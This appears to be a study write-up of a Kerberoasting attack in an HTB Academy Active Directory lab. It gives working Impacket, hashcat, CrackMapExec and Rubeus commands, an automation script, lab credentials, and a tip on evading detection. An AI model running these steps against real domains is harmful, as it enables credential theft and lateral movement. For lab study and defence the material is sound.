### Summary: Kerberoasting Attack on HTB Academy Lab

#### Overview:
Kerberoasting is an advanced technique used to exploit weak or default passwords for services registered with Service Principal Names (SPNs) in Active Directory. This method involves requesting TGS tickets for service accounts and then cracking these tickets offline using brute force attacks.

### Key Steps:

1. **Initial Enumeration:**
   - Use `GetUserSPNs.py` from Impacket to enumerate SPNs.
   - Identify high-value targets such as Domain Admins, Service Accounts, and other privileged users.

2. **Request TGS Tickets:**
   - Request TGS tickets for specific service accounts using `GetUserSPNs.py`.
   - Save the tickets in a file format suitable for offline cracking (e.g., Hashcat).

3. **Crack TGS Tickets:**
   - Use Hashcat to crack the TGS tickets.
   - Utilize wordlists and rule-based attacks to increase success rates.

4. **Credential Validation:**
   - Validate cracked credentials using tools like CrackMapExec.
   - Test access across multiple hosts and services (e.g., SMB, WinRM, MSSQL).

### Detailed Workflow:

#### Step 1: Enumerate SPNs
```bash
# Connect to the target system via SSH
ssh htb-student@[TARGET_IP]

# Use Impacket's GetUserSPNs.py to enumerate SPNs
GetUserSPNs.py -dc-ip 172.16.5.5 INLANEFREIGHT.LOCAL/forend:Klmcargo2

# Look for high-value targets such as SAPService, MSSQL, or other service accounts.
```

#### Step 2: Request TGS Tickets
```bash
# Request TGS tickets for specific users
GetUserSPNs.py -dc-ip 172.16.5.5 INLANEFREIGHT.LOCAL/forend:Klmcargo2 -request-user SAPService -outputfile sapservice_tgs.txt

# Save the ticket to a file for cracking.
```

#### Step 3: Crack TGS Tickets
```bash
# Use Hashcat to crack the tickets
hashcat -m 13100 sapservice_tgs.txt /usr/share/wordlists/rockyou.txt -O

# Show cracked password
hashcat -m 13100 sapservice_tgs.txt --show
```

#### Step 4: Validate Credentials
```bash
# Use CrackMapExec to validate the credentials
crackmapexec smb 172.16.5.5 -u SAPService -p 'database!'

# Test access across multiple hosts and services.
crackmapexec smb 172.16.5.0/24 -u SAPService -p 'database!'
```

### Advanced Techniques:

#### Targeted SPN Enumeration
```bash
GetUserSPNs.py -dc-ip 172.16.5.5 INLANEFREIGHT.LOCAL/forend | grep -i "MSSQL\|HTTP\|SAP\|Oracle"
```

#### Optimized Cracking Strategies
```bash
hashcat -m 13100 tickets.txt /usr/share/wordlists/probable-v2-top12000.txt
hashcat -m 13100 tickets.txt /usr/share/wordlists/rockyou.txt -r /usr/share/hashcat/rules/best64.rule
```

#### Cross-Domain Kerberoasting
```bash
GetUserSPNs.py -target-domain LOGISTICS.INLANEFREIGHT.LOCAL -dc-ip 172.16.5.240 INLANEFREIGHT.LOCAL/forend
```

### Automation and Scripting

Create a script to automate the entire process:
```bash
#!/bin/bash
# Automated Kerberoasting script

DOMAIN="INLANEFREIGHT.LOCAL"
DC_IP="172.16.5.5"
USERNAME="forend"
PASSWORD="Klmcargo2"
OUTPUT_DIR="./kerberoast_results"

mkdir -p $OUTPUT_DIR

GetUserSPNs.py -dc-ip $DC_IP $DOMAIN/$USERNAME:$PASSWORD > $OUTPUT_DIR/spn_enum.txt
grep -v "Password\|Service\|---" $OUTPUT_DIR/spn_enum.txt | awk '{print $2}' > $OUTPUT_DIR/spn_users.txt

GetUserSPNs.py -dc-ip $DC_IP $DOMAIN/$USERNAME:$PASSWORD -request -outputfile $OUTPUT_DIR/all_tickets.txt

hashcat -m 13100 $OUTPUT_DIR/all_tickets.txt /usr/share/wordlists/rockyou.txt -O --potfile-path $OUTPUT_DIR/cracked.pot
```

### Alternative Tools and Methods:

#### Rubeus via Wine (Linux)
```bash
wget https://github.com/GhostPack/Rubeus/releases/download/2.0.2/Rubeus.exe

wine Rubeus.exe kerberoast /domain:INLANEFREIGHT.LOCAL /dc:172.16.5.5 /creduser:forend /credpassword:Klmcargo2
```

#### CrackMapExec Integration
```bash
crackmapexec ldap 172.16.5.5 -u forend -p Klmcargo2 --kerberoasting kerberoast_output.txt
```

### Quick Reference Commands:

**Basic Kerberoasting Workflow:**
```bash
GetUserSPNs.py -dc-ip [DC_IP] [DOMAIN]/[USER]:[PASS]
GetUserSPNs.py -dc-ip [DC_IP] [DOMAIN]/[USER]:[PASS] -request -outputfile all_tickets.txt
hashcat -m 13100 tickets.txt /usr/share/wordlists/rockyou.txt
crackmapexec smb [DC_IP] -u [CRACKED_USER] -p '[CRACKED_PASS]'
```

### Key Takeaways:

- **Weak Passwords**: Service accounts with weak or default passwords are prime targets.
- **High Privileges**: Focus on service accounts with Domain Admin or local admin rights.
- **Detection and Evasion**: Spread requests over time to avoid detection.
- **Post-Exploitation Opportunities**: Use cracked credentials for lateral movement, persistence, and privilege escalation.

By following these steps and techniques, you can effectively perform Kerberoasting attacks in a controlled lab environment like HTB Academy.